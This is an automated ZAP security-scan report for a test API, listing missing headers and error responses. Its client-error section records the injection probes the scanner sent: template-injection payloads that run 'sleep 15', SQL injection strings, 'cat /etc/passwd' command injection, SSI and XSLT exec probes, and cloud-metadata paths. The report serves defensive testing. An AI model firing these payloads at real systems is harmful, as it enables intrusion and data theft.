# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 0 |
| Medium | 0 |
| Low | 3 |
| Informational | 3 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://naive-api:8000 | Percentage of responses with status code 4xx | 83 % |
| Info | Informational | http://naive-api:8000 | Percentage of responses with status code 2xx | 15 % |
| Info | Informational | http://naive-api:8000 | Percentage of responses with status code 3xx | 1 % |
| Info | Informational | http://naive-api:8000 | Percentage of endpoints with content type application/json | 100 % |
| Info | Informational | http://naive-api:8000 | Percentage of endpoints with method DELETE | 2 % |
| Info | Informational | http://naive-api:8000 | Percentage of endpoints with method GET | 12 % |
| Info | Informational | http://naive-api:8000 | Percentage of endpoints with method POST | 42 % |
| Info | Informational | http://naive-api:8000 | Percentage of endpoints with method PUT | 42 % |
| Info | Informational | http://naive-api:8000 | Count of total endpoints | 285    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| A Server Error response code was returned by the server | Low | 1 |
| Cross-Origin-Resource-Policy Header Missing or Invalid | Low | 3 |
| X-Content-Type-Options Header Missing | Low | 3 |
| A Client Error response code was returned by the server | Informational | 283 |
| Non-Storable Content | Informational | Systemic |
| Storable and Cacheable Content | Informational | Systemic |




## Alert Detail



### [ A Server Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Low (High)

### Description

A response code of 500 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://naive-api:8000/api/v1/projects
  * Node Name: `http://naive-api:8000/api/v1/projects ()({title,description,members:[{}],units:[{}]})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `500`
  * Other Info: ``


Instances: 1

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Cross-Origin-Resource-Policy Header Missing or Invalid ](https://www.zaproxy.org/docs/alerts/90004/)



##### Low (Medium)

### Description

Cross-Origin-Resource-Policy header is an opt-in header designed to counter side-channels attacks like Spectre. Resource should be specifically set as shareable amongst different origins.

* URL: http://naive-api:8000/healthz
  * Node Name: `http://naive-api:8000/healthz`
  * Method: `GET`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://naive-api:8000/openapi.json
  * Node Name: `http://naive-api:8000/openapi.json`
  * Method: `GET`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects
  * Node Name: `http://naive-api:8000/api/v1/projects ()({title,description,members:[{}],units:[{}]})`
  * Method: `POST`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``


Instances: 3

### Solution

Ensure that the application/web server sets the Cross-Origin-Resource-Policy header appropriately, and that it sets the Cross-Origin-Resource-Policy header to 'same-origin' for all web pages.
'same-site' is considered as less secured and should be avoided.
If resources must be shared, set the header to 'cross-origin'.
If possible, ensure that the end user uses a standards-compliant and modern web browser that supports the Cross-Origin-Resource-Policy header (https://caniuse.com/mdn-http_headers_cross-origin-resource-policy).

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Embedder-Policy ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Embedder-Policy)


#### CWE Id: [ 693 ](https://cwe.mitre.org/data/definitions/693.html)


#### WASC Id: 14

#### Source ID: 3

### [ X-Content-Type-Options Header Missing ](https://www.zaproxy.org/docs/alerts/10021/)



##### Low (Medium)

### Description

The Anti-MIME-Sniffing header X-Content-Type-Options was not set to 'nosniff'. This allows older versions of Internet Explorer and Chrome to perform MIME-sniffing on the response body, potentially causing the response body to be interpreted and displayed as a content type other than the declared content type. Current (early 2014) and legacy versions of Firefox will use the declared content type (if one is set), rather than performing MIME-sniffing.

* URL: http://naive-api:8000/healthz
  * Node Name: `http://naive-api:8000/healthz`
  * Method: `GET`
  * Parameter: `x-content-type-options`
  * Attack: ``
  * Evidence: ``
  * Other Info: `This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.
At "High" threshold this scan rule will not alert on client or server error responses.`
* URL: http://naive-api:8000/openapi.json
  * Node Name: `http://naive-api:8000/openapi.json`
  * Method: `GET`
  * Parameter: `x-content-type-options`
  * Attack: ``
  * Evidence: ``
  * Other Info: `This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.
At "High" threshold this scan rule will not alert on client or server error responses.`
* URL: http://naive-api:8000/api/v1/projects
  * Node Name: `http://naive-api:8000/api/v1/projects ()({title,description,members:[{}],units:[{}]})`
  * Method: `POST`
  * Parameter: `x-content-type-options`
  * Attack: ``
  * Evidence: ``
  * Other Info: `This issue still applies to error type pages (401, 403, 500, etc.) as those pages are often still affected by injection issues, in which case there is still concern for browsers sniffing pages away from their actual content type.
At "High" threshold this scan rule will not alert on client or server error responses.`


Instances: 3

### Solution

Ensure that the application/web server sets the Content-Type header appropriately, and that it sets the X-Content-Type-Options header to 'nosniff' for all web pages.
If possible, ensure that the end user uses a standards-compliant and modern web browser that does not perform MIME-sniffing at all, or that can be directed by the web application/web server to not perform MIME-sniffing.

### Reference


* [ https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/compatibility/gg622941(v=vs.85) ](https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/compatibility/gg622941(v=vs.85))
* [ https://community.owasp.org/Security_Headers ](https://community.owasp.org/Security_Headers)


#### CWE Id: [ 693 ](https://cwe.mitre.org/data/definitions/693.html)


#### WASC Id: 15

#### Source ID: 3

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 422 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000
  * Node Name: `http://naive-api:8000`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/
  * Node Name: `http://naive-api:8000/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/312558461633965445
  * Node Name: `http://naive-api:8000/312558461633965445`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api
  * Node Name: `http://naive-api:8000/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/
  * Node Name: `http://naive-api:8000/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/5620161819673701021
  * Node Name: `http://naive-api:8000/api/5620161819673701021`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1
  * Node Name: `http://naive-api:8000/api/v1`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/
  * Node Name: `http://naive-api:8000/api/v1/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/7894632176026163223
  * Node Name: `http://naive-api:8000/api/v1/7894632176026163223`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects%3Fkeyword=ZAP&dept_id=&lab_id=&course_id=&created_after=&created_before=&artifact_type=
  * Node Name: `http://naive-api:8000/api/v1/projects (artifact_type,course_id,created_after,created_before,dept_id,keyword,lab_id)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/2949392094706030013
  * Node Name: `http://naive-api:8000/api/v1/projects/2949392094706030013`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/6687211073664807960
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/6687211073664807960`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287/8813560059407228562
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/2911656009401887287/8813560059407228562`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/2912605947780028589
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/2912605947780028589`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/actuator/health
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/2724908277998646037
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/2724908277998646037`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/artifact_id/file/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/download/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/computeMetadata/v1/
  * Node Name: `http://naive-api:8000/computeMetadata/v1/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/latest/meta-data/
  * Node Name: `http://naive-api:8000/latest/meta-data/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/metadata/instance
  * Node Name: `http://naive-api:8000/metadata/instance`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/metadata/v1
  * Node Name: `http://naive-api:8000/metadata/v1`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/opc/v1/instance/
  * Node Name: `http://naive-api:8000/opc/v1/instance/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/opc/v2/instance/
  * Node Name: `http://naive-api:8000/opc/v2/instance/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/openstack/latest/meta_data.json
  * Node Name: `http://naive-api:8000/openstack/latest/meta_data.json`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("3961648764233203994.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("5;URL='https://3961648764233203994.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("5;URL='https://3961648764233203994.owasp.org/?John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()(";")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<xsl:value-of select=\"document('http://naive-api:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/
  * Node Name: `http://naive-api:8000/api/v1/projects/project_id/artifacts/manuscripts/ ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
